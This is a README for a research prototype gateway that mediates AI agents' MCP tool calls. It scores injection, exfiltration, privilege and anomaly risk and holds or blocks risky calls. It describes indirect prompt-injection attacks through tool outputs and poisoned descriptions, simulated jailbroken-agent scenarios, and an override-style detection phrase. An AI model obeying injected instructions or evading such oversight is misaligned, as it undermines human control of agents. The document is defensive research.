# Adaptive MCP Security Gateway for AI Agents

**Status: security-hardened research prototype** — tests, evaluation reports and a locally tested production-style deployment. OIDC single sign-on, secret rotation and the operations layer (off-box audit, backups, e-mail alerts) are implemented and tested locally in Docker. Not validated with real agent traffic.

Graduate project. The gateway sits between AI agents and sandboxed MCP tools, inspects every tool call, scores it across six independent security dimensions, and decides to allow, log, hold for a human or block — with an auditable explanation for every decision.

---

## Reproduce in five steps

Requirements: **Python 3.11 or newer** (tested on 3.11 and 3.14), git, about 3 GB of disk for the dependencies,
and an internet connection to download the trained models from the public release (no GitHub sign-in). No GPU
and no API keys are needed. Tested on macOS (Apple silicon) and Ubuntu (CI).

```bash
# 1. Clone and install (about 1-2 minutes)
git clone https://github.com/PavanPraneethKatakam/mcp-security-gateway.git
cd mcp-security-gateway
python3 -m venv .venv && source .venv/bin/activate        # Windows: .venv\Scripts\activate
python -m pip install -r requirements.txt

# 2. Download the trained models (1.6 GB, SHA-256 checked) from the release "models-v2"
python scripts/download_models.py   # --model-a-only: 268 MB, serves model A instead of the default O cascade

# 3. Regenerate the datasets (seed 42, deterministic, a few seconds)
python scripts/generate_data.py --samples 10000 --seed 42
python scripts/build_hardneg.py

# 4. Check it works: the seven attack scenarios, then the test suite
python scripts/demo.py          # expect: 7/7 scenarios behaved as expected
python -m pytest -q             # expect: 1111 passed, 10 skipped (about 2 minutes)

# 5. Run the gateway and open the web console
python -m uvicorn app.main:app  # then open http://127.0.0.1:8000/
```

> **Why `python -m ...`?** Every command runs through the virtual environment's own Python, so a `pytest`, `pip` or
> `uvicorn` installed elsewhere on your machine (for example an old system Python) can't be picked up by mistake.
> If a bare `pytest` fails with `TypeError: required field "lineno" missing from alias`, that is an old pytest from
> outside the venv: use `python -m pytest -q` (or run `hash -r` in zsh/bash, or open a new terminal).
> Check the venv is active with `python -c "import sys; print(sys.prefix)"`; it should end in `.venv`.

Or run steps 2 to 4 plus the evaluation with one command: `python scripts/reproduce.py`
(`--quick` skips the evaluation; `--train` trains the models instead of downloading them).

**Reproducing the reported numbers.** `python scripts/evaluate.py --skip-benchmarks` regenerates
`reports/evaluation.md`, `reports/evaluation_extended.md` and `reports/figures/` from the downloaded models
(about 12 minutes on a laptop; add `--core-only` for the 2-minute core report). Because the reports are committed, `git diff reports/` shows what changed, and the
detection numbers should match. Only the timing columns change from machine to machine.

**Which model is served.** The default prompt-injection model is **candidate O**, the first of 14 candidates to
pass the pre-registered promotion gate ([section 9](#9-model-training), `reports/experiment_i.md` section 20).
It runs model A (DistilBERT) first, then a BGE guard and two veto classifiers, with a sentence-embedding probe
and an NLI model to confirm borderline attacks. It is installed in `app/models/injection_cascade/`. If that
directory is absent (`--model-a-only`, or a model you trained yourself) the gateway serves model A alone, and
`GET /health` shows which `model_dir` is loaded.

**Offline or behind a proxy?** Download `model.safetensors`, `isolation_forest.joblib` and
`injection_cascade.tar.gz` from the
[models-v2 release](https://github.com/PavanPraneethKatakam/mcp-security-gateway/releases/tag/models-v2) in a
browser and run `python scripts/download_models.py --from ~/Downloads`. The GitHub CLI or `GITHUB_TOKEN` is used as a fallback.
**To train from scratch instead**, run `python scripts/train.py --model all --seed 42` after step 3 (about
40 minutes on an Apple GPU, longer on CPU). This retrains model A, which is then served alone; the O cascade is
rebuilt with `training/build_cascade_stack.py` (see `reports/experiment_i.md`). A retrained classifier comes out
close to the reported one but not bit-identical across hardware.

| What you run | Expected result |
|---|---|
| `python scripts/download_models.py --check` | `ok` for all three (model A, Isolation Forest, O cascade) |
| `python scripts/demo.py` | `7/7 scenarios behaved as expected` (decisions in [section 15](#15-attack-scenarios)) |
| `python -m pytest -q` | `1111 passed, 10 skipped`. The skips need optional benchmark data and experiment corpora. Redis tests also skip when `redis-server` is not installed. With `--model-a-only` the three former known limitations run as strict xfails. |
| `python scripts/evaluate.py --skip-benchmarks` | detection numbers equal to the committed `reports/evaluation*.md` |
| `python -m uvicorn app.main:app` | web console at `http://127.0.0.1:8000/`. Run the attack simulations from its *Attack simulations* tab. |

Optional extras (not needed for the results above): the PromptBench/HarmBench benchmark evaluation
(`python scripts/setup.py --with-benchmarks`, then train experiments B and C, see [section 9](#9-model-training)),
the live LLM demo ([section 11](#live-ai-demo-a-real-llm-chooses-the-tool-calls), needs an API key) and Docker
(`docker compose up --build`, [`docs/deployment.md`](docs/deployment.md)).

> Note: `python scripts/setup.py` retrains the anomaly model. If you downloaded the models, use step 3 instead
> so the downloaded file is kept.

---

## 1. Project overview

An LLM agent can only act on the world through tools. This project is a **policy enforcement point** between agents and MCP tools: agents never hold a reference to a tool implementation, and the only way they reach a tool is by submitting a call that the gateway inspects, scores and either allows, logs, holds for a human, or blocks.

Core properties (all visible in the source):

* **Mediation is structural, not optional.** `GatewayToolClient` (`app/gateway/interceptor.py`) is the only way agents reach MCP tools; agents never touch tool implementations.
* **Six independent security dimensions** per call: `tool_risk`, `data_sensitivity`, `permission_scope`, `prompt_injection`, `behavioral_anomaly`, `external_risk`.
* **A transparent composite score** combining them, returned as a `RiskExplanation` and persisted with every event.
* **Fail-closed defaults**: malformed requests, oversized payloads, invalid identifiers, unknown agents/tools, permission violations, analyzer exceptions and analyzer timeouts all push towards `BLOCK`.
* **Human-in-the-loop**: scores in the approval band are held in an approval queue rather than executed.
* **Everything security-relevant is configuration** (`config/policy.yaml`): tool registry, agent capability manifests, weights, thresholds, override floors, allowlists and limits.
* Ships both as an in-process library (`build_gateway`) and as a FastAPI service (`app/main.py`, default `http://127.0.0.1:8000`).
* **The gateway protects itself too** (2026-09 hardening): API-key authentication with `viewer` / `operator` / `admin` / `agent` roles, agent identity bound to the credential, per-principal rate limits, request-size limits, strict fail-closed policy validation with a policy version/hash on every decision, append-only hash-chained audit tables, and approvals that are HMAC-bound, atomic and **revalidated before execution**. Local development is unchanged: loopback requests work without a key (`GATEWAY_ENV=development`).

Security documentation: [`docs/security-model.md`](docs/security-model.md) · [`docs/approval-security.md`](docs/approval-security.md) · [`docs/threat-model.md`](docs/threat-model.md) · [`docs/evaluation-methodology.md`](docs/evaluation-methodology.md) · [`docs/deployment.md`](docs/deployment.md).

Detection can be run **rule-only** (`GATEWAY_DETECTION_MODE=rules`) or **ML-enhanced** (`GATEWAY_DETECTION_MODE=ml`), and the evaluation report compares the two.

---

## 2. Problem statement

AI agents built on MCP-style tool access can be induced or instructed to call tools they should not call, with arguments they should not send, to destinations they should not reach. The dangerous cases are cross-cutting rather than single-signal:

* a **prompt injection** arriving through a tool *output* (indirect injection) or a poisoned *tool description*, which then steers a later, superficially legitimate call;
* a **least-privilege violation**, where a research agent calls `shell_command` or a data agent issues `http_request`;
* **PII exfiltration**, where sensitive data (SSN, credit card, person name) leaves to a non-allowlisted or outright suspicious endpoint;
* **behavioural drift**, where a session stops doing what it was doing and starts exporting, posting and emailing;
* **unusual outbound communication**, where a call reaches a host outside the allowlist or with a suspicious TLD/keyword.

A single rule, a single classifier or a single anomaly score catches only part of this. The project's problem is therefore: build one enforcement point that (a) evaluates several independent signals per call, (b) combines them into a score a human can audit, (c) fails closed when it cannot decide, and (d) routes genuinely ambiguous calls to a human instead of silently allowing or silently blocking them. The evaluation report shows exactly where the rule baseline is sufficient and where it is not — e.g. rule-only recall on `prompt_injection` is **0.000** while the ML-enhanced gateway reaches **1.000**.

---

## 3. Architecture

```
                 inspect ─► score ─► decide ─► execute / hold / block ─► guard output ─► audit
agent tool call ───────────────────────────────────────────────────────────────► tool result

AGENTS (LangGraph) ─► GatewayToolClient ─► GATEWAY (FastAPI / in-process)
                                            validate ─► duplicate check
                                              ─► SIX ANALYZERS
                                                 tool_risk · permission_scope · data_sensitivity
                                                 prompt_injection · behavioral_anomaly · external_risk
                                              ─► RISK SCORER (weighted + peak blend + override floors)
                                              ─► DECISION ENGINE (4 tiers, boundary convention)
                                                 ├─ ALLOW / ALLOW_AND_LOG → MCP TOOL SERVER (sandbox)
                                                 ├─ HUMAN_APPROVAL_REQUIRED → APPROVAL QUEUE (TTL 900 s)
                                                 └─ BLOCK (not executed)
                                              ─► EVENT STORE + OTel spans + JSON logs + metrics
```

The full component diagram, request lifecycle, analyzer semantics, scoring formula and worked example are in **[docs/architecture.md](docs/architecture.md)**.

---

## 4. Threat model

The gateway assumes an adversary who can influence what an agent reads (tool outputs, fetched pages, tool descriptions) and can therefore attempt to redirect the agent's *next* tool call. It does not trust tool outputs, does not trust advertised tool descriptions unless they match the registry (description pinning), and does not trust the agent's own capability claims — those come from `config/policy.yaml`.

In scope: prompt injection (direct and indirect), privilege escalation / least-privilege violation, PII exfiltration to external destinations, anomalous session behaviour, and outbound communication to non-allowlisted or suspicious endpoints. Out of scope: compromise of the gateway process itself, host-level attacks, and security of the agent's own reasoning.

The full threat model — attacker classes, assets, trust boundaries, and the fail-closed mitigations for each category — is in **[docs/threat-model.md](docs/threat-model.md)**.

---

## 5. System components

### Six analyzers (`app/security/`, execution order fixed by `ANALYZER_ORDER`)

| # | Analyzer | Method | What it does |
|---|---|---|---|
| 1 | `tool_risk` | `rules` | Static baseline risk from the tool registry (`read_file` 0.10 … `shell_command` 0.90); unknown tools score `1.0` (fail closed). |
| 2 | `permission_scope` | `rules` | Least privilege: agent manifest vs. tool registry. `unknown_agent` / `unknown_tool` / `tool_not_in_manifest` → 1.0, `missing_permissions` → 0.8, otherwise 0.0. |
| 3 | `data_sensitivity` | detector-driven (DLP) | PII/sensitive-data detection in call parameters and textual content; also supplies redaction. |
| 4 | `prompt_injection` | `rules` / `ml` / `fallback` | Scans `tool_description` (except registry-identical descriptions), `prior_tool_output` and textual parameters. **Does not scan `context.user_task`** by design. |
| 5 | `behavioral_anomaly` | `rules` / `ml` / `fallback` | Session history window of 10 events; reports the current call's history entry for session bookkeeping. |
| 6 | `external_risk` | `rules` | Destination extraction (`http_request` URL host, `send_email` recipient domains), allowlisting, suspicious TLD/keyword detection, noisy-OR combination with DLP and injection signals. |

Each analyzer returns a `DimensionScore{score, reasons, details, method, latency_ms}` where `method` is `"rules" | "ml" | "fallback" | "error"`. Analyzers run in worker threads with a `5.0 s` timeout; a timeout or exception yields score `1.0` with `method="error"` (fail closed).

### Risk scorer (`app/gateway/risk_scorer.py`)

```
weighted  = Σ_i (w_i · s_i) / Σ_i w_i
peak      = max_i s_i
composite = (1 − peak_blend) · weighted + peak_blend · peak
composite = max(composite, floor of every triggered policy override)
composite = round(min(1.0, max(0.0, composite)), 4)
```

Weights: `tool_risk` 0.15, `data_sensitivity` 0.20, `permission_scope` 0.20, `prompt_injection` 0.15, `behavioral_anomaly` 0.10, `external_risk` 0.20; `peak_blend: 0.4`. Override floors: `unknown_agent` 0.90, `unknown_tool` 0.90, `permission_violation` 0.90, `pii_exfiltration` 0.90 (requires `min_severity: 0.7`), `suspicious_destination` 0.70, `high_prompt_injection` 0.70 (requires `min_score: 0.85`).

### Decision engine (`app/gateway/decision_engine.py`)

Four tiers. **Boundary convention: each tier's lower bound is inclusive and its upper bound is exclusive; `1.0` belongs to `BLOCK`.**

| Range | Decision |
|---|---|
| `[0.00, 0.30)` | `ALLOW` |
| `[0.30, 0.70)` | `ALLOW_AND_LOG` |
| `[0.70, 0.90)` | `HUMAN_APPROVAL_REQUIRED` |
| `[0.90, 1.00]` | `BLOCK` |

With the shipped thresholds, exactly `0.30` is `ALLOW_AND_LOG`, `0.70` is `HUMAN_APPROVAL_REQUIRED`, and `0.90` is `BLOCK`. `decide` fails closed: `None`, `NaN`, `< 0.0` or `> 1.0` returns `BLOCK`. Only `ALLOW` and `ALLOW_AND_LOG` execute immediately.

### Approvals (`app/gateway/approval.py`)

`HUMAN_APPROVAL_REQUIRED` calls are held with TTL **900 s**. Each hold creates an immutable `ApprovalRecord` bound to the exact request by an HMAC (`request_hash`) and to the policy by `policy_version`/`policy_hash`; it exposes only **redacted** parameters, while the raw request is stored encrypted and deleted on resolution/expiry. Statuses `PENDING → APPROVED | DENIED | EXPIRED` change only through atomic compare-and-set transitions (no double approval, also across replicas). With OIDC sign-in, separation of duties applies: no one approves or denies a call they submitted, and `shell_command`, `database_update` and `export_data` need two distinct approvers ([`docs/security-model.md`](docs/security-model.md) §3b). Approval **revalidates** before executing — hash, identity, manifest, policy version and a full re-analysis — and executes exactly once; denial never executes. Every step is audited. Details: [`docs/approval-security.md`](docs/approval-security.md).

### Argument policy (`app/security/argument_policy.py`, `app/security/sql_catalog.py`)

Agents are scoped not only to tools but to what they do with them:

```yaml
admin-agent:
  argument_rules:
    database_update: {tables: [orders], operations: [update]}
    write_file:      {paths: ["generated_*.txt", "reports/**", "notes/**"]}
    shell_command:   {commands: [date, ls, whoami, pwd, echo]}
    send_email:      {recipient_domains: allowlist, max_recipients: 5}
```

SQL rules are enforced by compiling the statement against a schema-only copy of the database and reading
SQLite's authorizer callbacks, so subqueries, CTEs and `SELECT *` cannot hide a table or column. A violation is
treated like calling a forbidden tool (blocked), and the policy refuses to load if any high-risk tool is granted
without rules. Details: [`docs/security-model.md`](docs/security-model.md#3a-argument-policy--implemented).

### Canonicalisation (`app/security/canonical.py`)

Before scoring, every untrusted text is canonicalised: invisible and bidi characters removed, NFKC, letter-spaced
words joined, non-Latin lookalike letters inside Latin words mapped to ASCII (Unicode `confusables.txt`). The rule
and ML detectors score that canonical text plus extra variants — a de-leeted copy and payloads decoded from
base64/url-safe base64, hex, percent-encoding, HTML entities, `\u` escapes and Unicode tag characters (depth ≤ 2, ≤ 16 KB decoded) —
and the maximum wins. Obfuscation is never evidence on its own; rare techniques (invisible characters, lookalikes,
spacing, base64/hex, decode limits) raise a rule score that is already > 0 by a 0.20 noisy-OR term. It is used for
scoring only; agents and the output guard see the original text. Evidence: `reports/detection_quality_check.md`.

### Output guard (`app/gateway/output_guard.py`)

Before a tool result reaches the agent, sentences that score as prompt injection are replaced with
`[gateway: removed instruction-like text]` (a string is withheld when most of it would be removed), and once
a session is risky (tainted, an external call made, or an output sanitised) PII in results is masked. It fails
closed, applies to approved calls too, never changes decisions, and records counts and a hash of the original
— never the removed text. Configured in the `output_guard:` section of `config/policy.yaml`; details in
[`docs/security-model.md`](docs/security-model.md#8a-output-guard--implemented).

### Operations (`app/ops/`)

An ops sidecar ships every audit row and the hash-chain heads to create-only, immutable storage outside the host,
takes verified backups of the audit store and Redis, and e-mails the owner when an incident starts and when it clears
(failed-login bursts, approval replays, integrity failures, backlog, failed backups). An outside watcher (Azure
Function) reports a gateway that is down while its host is running, never a host stopped on purpose. Details:
[`docs/operations.md`](docs/operations.md).

### MCP sandbox tools (`app/mcp/server.py`, `app/mcp/client.py`)

Ten sandboxed tools: `read_file`, `search_files`, `get_user_profile`, `database_query`, `write_file`, `http_request`, `export_data`, `database_update`, `send_email` (simulated; recorded in the outbox, never delivered), `shell_command` (simulated, allowlisted shell). The gateway executes them through `MCPToolExecutor` — it never calls tool functions directly. `build_gateway_proxy_server` exposes the same tools but routes every handler through the gateway.

### LangGraph agents (`app/agents/`)

A supervisor graph: `START → route → research | data | admin → END`, each agent running `plan → act → observe → (act | finish)`. Routing is keyword-based (research is the default). Plans are deterministic and rule-based, so demos and tests are reproducible. Every call propagates `user_task`, `prior_tool_output` and `tool_description`.

### Telemetry (`app/telemetry/`)

OpenTelemetry spans (`gateway.tool_call` root, `analyzer.<name>` ×6, `mcp.call_tool` on executions), structured JSON logs (decision logs carry **redacted** parameters), and in-process metrics. `GET /metrics` returns the snapshot plus `events_stored`, `pending_approvals` and `spans_recorded`. Every decision writes a `SecurityEvent` to `audit_events.db`.

### Dashboard (`dashboard/app.py`)

A Streamlit UI that reads the gateway API (`GATEWAY_API_URL`): events, decisions, risk explanations, approvals and metrics.

---

## 6. Installation

Developed on **Python 3.14**; also tested on **Python 3.11** (CI). The quickest path is [Reproduce in five steps](#reproduce-in-five-steps).

```bash
python3 -m venv .venv && source .venv/bin/activate   # Windows: .venv\Scripts\activate
python -m pip install -r requirements.txt            # or the exact environment: requirements.lock
python scripts/setup.py                 # base setup
python scripts/setup.py --with-injection  # also fetch the external injection dataset / injection extras
```

`requirements.lock` pins the exact environment the reported results were produced with (Python 3.14, macOS arm64).

Docker is **built and tested** (`docker compose up --build`: Redis + gateway + Streamlit; Docker Engine 29 on Colima). A production-style stack (HTTPS reverse proxy with console login, API keys, production mode, password-protected Redis) is in `deploy/production/` and verified by `python deploy/production/verify.py` (`reports/production_check.md`). See [`docs/deployment.md`](docs/deployment.md).

---

## 7. Environment setup

Copy `.env.example` to `.env` and adjust. Every setting is optional; defaults work for local development. All variables use the `GATEWAY_` prefix.

| Variable | Purpose / default |
|---|---|
| `GATEWAY_DETECTION_MODE` | `ml` uses trained models when present and falls back to rules otherwise; `rules` forces the baseline. Default `ml`. |
| `GATEWAY_POLICY_FILE` | Policy file (`config/policy.yaml`). |
| `GATEWAY_DATA_DIR` | Data directory (`data`). |
| `GATEWAY_MODELS_DIR` | Models directory (`app/models`). |
| `GATEWAY_INJECTION_MODEL_DIR` | Injection classifier dir (`app/models/prompt_classifier`). |
| `GATEWAY_ANOMALY_MODEL_PATH` | Isolation Forest path (`app/models/anomaly_model/isolation_forest.joblib`). |
| `GATEWAY_TRUST_CLIENT_TIMESTAMPS` | Use agent-reported timestamps (reproducible replays); `true`. Set `false` in production. |
| `GATEWAY_LOG_LEVEL` | `INFO`. |
| `GATEWAY_LOG_JSON` | `true`. |
| `GATEWAY_OTEL_EXPORTER_ENDPOINT` | Optional OTLP/HTTP collector (e.g. `http://localhost:4318/v1/traces`). Unset runs without one. |
| `GATEWAY_OTEL_CONSOLE` | `false`. |
| `GATEWAY_API_URL` | Where agents (HTTP mode) and the dashboard reach the API: `http://127.0.0.1:8000`. |
| `GATEWAY_ENV` | `development` (default: loopback requests without a key act as `local-dev`) or `production` (keys, secret and shared state required; startup fails closed otherwise). |
| `GATEWAY_API_KEYS` / `GATEWAY_API_KEYS_FILE` | API keys as `name:role:sha256[:agent_id[:expires_unix]]` (digests only; generate with `python scripts/create_api_key.py`). |
| `GATEWAY_DEV_LOCAL_ROLE` | Role of the development loopback principal: `admin` (default), `operator`, `viewer`, `none`. |
| `GATEWAY_DEV_TRUSTED_CIDRS` | Development only: extra networks treated like loopback (e.g. Docker bridge). |
| `GATEWAY_STATE_BACKEND` / `GATEWAY_STATE_DB_PATH` / `GATEWAY_REDIS_URL` | `memory` (default, single process), `sqlite` (shared file, one host) or `redis` (shared across hosts); production requires `sqlite` or `redis`. |
| `GATEWAY_APPROVAL_SECRETS` | Rotatable approval keyring `kid:secret,kid:secret` (first = current, each ≥ 32 chars); required in production (or `GATEWAY_APPROVAL_SECRET`), shared by replicas. Rotate with `scripts/rotate_secret.py`. |
| `GATEWAY_APPROVAL_SECRET` | Single approval secret (≥ 32 chars); used as keyring entry `default` when `GATEWAY_APPROVAL_SECRETS` is unset. |
| `GATEWAY_APPROVAL_ALLOW_ORPHANED` | `false`: startup refuses pending approvals whose key was removed from the keyring. |
| `OPS_AUDIT_STORE_URL` / `OPS_BACKUP_STORE_URL` / `OPS_STORE_DIR` | Ops sidecar: off-box store SAS URLs (from `deploy/azure/storage-setup.sh`), or a local `file://` directory. |
| `OPS_ALERT_TO` / `OPS_SMTP_USER` / `OPS_SMTP_HOST` / `OPS_SMTP_PORT` / `OPS_SMTP_PASSWORD_FILE` | Alert e-mail (set by `make_secrets.py --ops`; the password is a Docker secret file). |
| `GATEWAY_OIDC_ISSUER` / `GATEWAY_OIDC_AUDIENCE` / `GATEWAY_OIDC_JWKS_URI` | OIDC sign-in (enabled when the issuer is set): ID tokens are verified against the provider's JWKS; roles come from `identity.oidc.role_map` in `config/policy.yaml`. |
| `GATEWAY_API_TOKEN` | Bearer token that agents (HTTP mode), `scripts/demo.py --api` and the Streamlit dashboard send. |
| `GATEWAY_INJECTION_CACHE_SIZE` | LRU cache of classifier results per text segment (default 2048; 0 disables). |
| `GATEWAY_PARALLEL_ANALYZERS` | Run independent analyzers concurrently (default `true`; results are identical either way). |

Additional settings supported by `app/config.py`: `GATEWAY_DATASETS_DIR`, `GATEWAY_REPORTS_DIR`, `GATEWAY_INJECTION_BASE_MODEL` (default `distilbert-base-uncased`).

---

## 8. Dataset creation

```bash
python scripts/generate_data.py --samples 10000 --seed 42
```

Generates the synthetic corpora used by both models:

* **Prompt-injection corpus** — injection and benign text organised into **template families**. The split is **family-level held-out**: whole template families are held out for test, so test phrasings never appear in training. The trained run produced `train_size = 4278`, `val_size = 403`, `test_size = 865`.
* **Behavioural-anomaly corpus** — normal and anomalous tool-call **sequences** (patterns include `burst`, `exfil_chain`, `external_spray`, `privilege_probe`, `sensitive_sweep`, `tool_hopping`). The trained run used `n_sequences = 8000`, giving `n_windows = 71776` windows of length `window = 10` over `n_features = 28`.
* **External data** — `deepset/prompt-injections` is incorporated as an external public benchmark: `external_sources.deepset_prompt_injections = 546` samples were used, and the evaluation scores against `deepset_prompt_injections_test (n=116)`.

* **PromptBench and HarmBench** (`python scripts/setup.py --with-benchmarks`) — downloaded from their official
  repositories at pinned commits (both MIT), SHA-256 verified, stored in git-ignored `datasets/raw/`, and built into
  decontaminated splits in `datasets/benchmarks/` by `training/benchmarks.py`. Neither is a prompt-injection dataset
  in its native form, so labels are mapped by explicit, documented rules: PromptBench adversarial prompts are benign
  task instructions (label 0, hard negatives, split by whole task); raw HarmBench behaviours are harmful requests
  (no injection label — reported as a flag rate); a derived *HarmBench-indirect* set embeds each behaviour in a tool
  output either addressed to the agent (1) or quoted as data (0). Exact and MinHash near-duplicates of any training
  sample are removed from validation and test sets. Details: `docs/evaluation-methodology.md`, section 7.

Seed is `42` throughout, so data generation and training are reproducible.

---

## 9. Model training

```bash
python scripts/train.py --model injection|anomaly|all [--epochs N] [--max-length N]
```

Benchmark experiments (same recipe; written to `app/models/experiments/<name>/`, never over the shipped model):

```bash
python scripts/train.py --experiment B_synthetic_plus_benchmarks    # + PromptBench train tasks + HarmBench-indirect train
python scripts/train.py --experiment C_synthetic_plus_promptbench   # + PromptBench train tasks only
```

### Default injection model: the O cascade (`app/models/injection_cascade`)

Since 2026-11 the gateway serves **candidate O**, the first of 14 candidates (B to O) to pass the promotion gate
declared before any of them was trained (`training/promotion_gate.py`): benign false-positive rate, recall, the
three former known limitations, and gateway benign false-positive rate. Each stage only runs when the one before
is unsure:

1. **Model A** (DistilBERT, below) scores every segment.
2. **Veto**: a document is cleared when both veto classifiers (G and F) score it below 0.01, or the BGE-small
   guard scores it below 0.06 and G below 0.15. The guard was retrained on defensive security writing that
   describes attacks for human readers, which is what model A flagged.
3. **Boost**: a borderline attack is raised when the guard is at least 0.85 and the classifiers, a linear probe on
   sentence embeddings or an NLI model ("the author wants the assistant to stop following its previous
   instructions") agree.

All thresholds were fixed on validation data before the test sets were scored. Compared with model A alone:

| Check | Model A | O (default) |
|---|---|---|
| `research/llm_security.md`, `research/mcp_overview.md` (benign; must be < 0.6) | 0.98, 0.99 | 0.30, 0.30 |
| Fluent paraphrase attack (must be ≥ 0.85) | missed | 0.90 |
| Gandalf recall | 0.705 | 0.955 |
| Jailbreak benign false-positive rate | 0.301 | 0.057 |
| Gateway benign traces wrongly flagged (of 167) | 5 (3.0%) | 2 (1.2%) |
| Gateway recall, all attacks | 0.990 | 0.990 |

Cost: 1.4 GB of models instead of 268 MB, and more latency on the calls that reach the guard
(`reports/evaluation.md`). Caveat: the two research documents were inspected while diagnosing candidate N; none of
their text was used for training or tuning, but they are no longer fully unseen. Full record:
`reports/experiment_i.md` sections 19 and 20.

### Prompt-injection classifier, model A (from `app/models/prompt_classifier` metadata)

| Setting | Value |
|---|---|
| Base model | `distilbert-base-uncased` |
| Seed | `42` |
| Epochs | `2` |
| Learning rate | `5e-05` |
| Batch size | `16` |
| Max length | `128` |
| Device | `mps` |
| Train / val / test size | `4278` / `403` / `865` |
| Threshold | `0.5` |
| Training time | `2524.132555961609 s` |

Validation metrics: accuracy `1.0`, precision `1.0`, recall `1.0`, F1 `1.0`. Test metrics on the held-out families: accuracy `0.9907514450867052`, precision `0.9831932773109243`, recall `1.0`, F1 `0.9915254237288136`.

### Behavioural anomaly detector (from `app/models/anomaly_model` metadata)

| Setting | Value |
|---|---|
| Model | Isolation Forest (`isolation_forest.joblib`) |
| Sequences / windows | `8000` / `71776` |
| Features | `28` (window `10`, seed `42`) |
| Reference quantiles | p50 `0.47792092559448185`, p99 `0.6271845904963425`, p_ref `0.631416613189793` |
| Training time | `6.529138088226318 s` |

The 28 features cover tool-category fractions, external/sensitive/violation fractions, novel-transition fraction, tool rarity, timing/density features, base-risk aggregates and agent role indicators. Features flagged as out of support (`cat_frac_identity`, `cat_frac_unknown`, `violation_frac`, `novel_transition_frac`, `burst_frac`, `role_unknown`) are noted in the metadata.

### How models are loaded, fallback, and warm-up

* `GATEWAY_DETECTION_MODE=ml` uses the trained models **when present** and **falls back to rules** if a model is absent or corrupt — it never crashes the gateway. `GATEWAY_DETECTION_MODE=rules` forces the rule-only baseline.
* **Warm-up at startup**: `build_gateway` calls `analyzer.warm_up()` on every analyzer immediately after constructing the gateway, so request handling never pays for model loading inside the `5.0 s` analyzer timeout.
* Detection mode is per-analyzer-method: a `DimensionScore` carries `"ml"`, `"rules"`, `"fallback"` or `"error"`, and the mode is stored on each event as `detection_mode`.
* **Model binaries are gitignored**: the `.joblib` and transformer weights are not committed. Download the exact files behind the reported results with `python scripts/download_models.py` (GitHub release `models-v2`, SHA-256 checked), or produce them with the training commands above.

---

## 10. Running the gateway

```bash
python -m uvicorn app.main:app --reload
```

Serves the FastAPI app on `http://127.0.0.1:8000`. To run the gateway with the rule-only baseline instead of ML, set `GATEWAY_DETECTION_MODE=rules` before starting (`GATEWAY_DETECTION_MODE=ml|rules`).

Key routes: `GET /health`, `POST /tool-call`, `POST /evaluate` (dry run, no execution/storage/learning), `GET /events`, `GET /events/{event_id}`, `GET /risk/explain/{event_id}`, `GET /metrics`, `GET /approvals`, `POST /approvals/{id}/approve|/deny`, `GET /scenarios`, `POST /scenarios/{name}`, `POST /admin/reset`.

Every route except `/healthz`, `/ui/` and `/` requires a role; in development the local browser and scripts on loopback are authenticated automatically as `local-dev`. New read-only routes: `GET /audit/log`, `GET /audit/verify` (hash-chain check), `GET /evaluation/summary`. See [`docs/security-model.md`](docs/security-model.md) for the role matrix and rate limits.

For an embedded deployment, `build_gateway(...)` builds the same pipeline in-process without any HTTP service.

---

## 11. Running the agents

```bash
python scripts/demo.py [--scenario NAME] [--api URL] [--agents]
```

* Without `--api`, the demo builds an in-process gateway.
* With `--api URL`, every agent call goes over HTTP to the FastAPI service.
* `--agents` runs the LangGraph supervisor path.
* `--scenario NAME` runs a single named scenario (see section 15).

The agent CLI itself:

```bash
python -m app.agents.graph [--agent NAME] [--task TEXT] [--api URL] [--json]
```

Each agent (`research-agent`, `data-agent`, `admin-agent`) runs `plan → act → observe`, submitting every step through the gateway; `BLOCK` marks the run blocked and `HUMAN_APPROVAL_REQUIRED` marks it awaiting approval.

---

### Live AI demo (a real LLM chooses the tool calls)

```bash
python scripts/live_demo.py                              # in-process gateway, all scenarios
python scripts/live_demo.py --api http://127.0.0.1:8000  # a running gateway: calls appear in the web console
python scripts/live_demo.py --compromised                # simulate a jailbroken model that obeys documents
```

`app/agents/llm_agent.py` gives a real model (default `deepseek-flash`, any OpenAI-compatible API via
`LIVE_LLM_BASE_URL` / `LIVE_LLM_MODEL` / `LIVE_LLM_API_KEY`) the full MCP tool list and a task. The model is not told about
the gateway; every tool call it makes goes through `GatewayToolClient`, and it sees the gateway's answer. Scenarios: benign
summary, poisoned web page, subtle "licence check" injection, privilege escalation (shell), plausible and obvious
exfiltration, PII by e-mail. Each run writes `reports/live_demo/*.md`. Observed with `deepseek-flash` (outputs vary):

* the model itself **refused** the obvious attacks and did not act on the injected instructions, even in `--compromised`
  mode — the model's own judgment is the first layer;
* when it did act, the **gateway blocked** what policy forbids: `shell_command` for the research agent, `http_request`
  uploads by the data agent (permission scope), and held `export_data` of customer PII for approval;
* a known false positive appeared with model A (the default before O): search results containing benign security
  prose ("the gateway should evaluate every call…") scored as injection, tainted the session, and later benign calls
  were held for approval. The O cascade scores the workspace's security documents 0.30, below the 0.6 taint threshold;
  the live demo has not been rerun with O;
* a client bug found by the demo and fixed: `GatewayToolClient` forwarded `str(dict)` of structured results as
  `prior_tool_output`, which the classifier scored as injection (0.79 for a table listing); it now forwards the text values.

## 12. Running the dashboard

### Web console (recommended)

The gateway serves its own console. Start the API (section 10) and open **http://127.0.0.1:8000/**, which redirects to `/ui/`. It is a single static page (`dashboard/web/index.html`, plain HTML/CSS/JS with no build step) that polls the API every 3 s and updates without reloading. It has:

* **Overview**: call, block, pending-approval and latency totals, risk per call against the thresholds, the decision mix, per-agent stats, mean pressure on each signal, and recent activity.
* **Live traffic**: a streaming table with decision filters and search.
* **Event drawer**: click any call, bar or row to see its verdict, all six signals with their method (ML / rules / regex) and their own reasons (from `/risk/explain`), how the score was computed, and the redacted request.
* **Attack simulations**: run each scenario, or all of them, and see the steps as a pipeline.
* **Playground**: presets or hand-written requests. **Evaluate** (dry run) or **Send through gateway**.
* **Approvals**: approve or deny held calls, with live expiry countdowns and a history.
* **Audit log**: filter, sort, page through and export to CSV.

All API-supplied text is HTML-escaped before rendering, because tool arguments and reasons can contain attacker-controlled content. To point the page at another API, add `?api=http://host:port`.

### Streamlit dashboard (alternative)

```bash
python -m streamlit run dashboard/app.py
```

The dashboard reads the gateway API. Point it at the service with `GATEWAY_API_URL` (default `http://127.0.0.1:8000`):

```bash
GATEWAY_API_URL=http://127.0.0.1:8000 python -m streamlit run dashboard/app.py
```

Run it from the repository root so the dark theme in `.streamlit/config.toml` is picked up. Tabs:

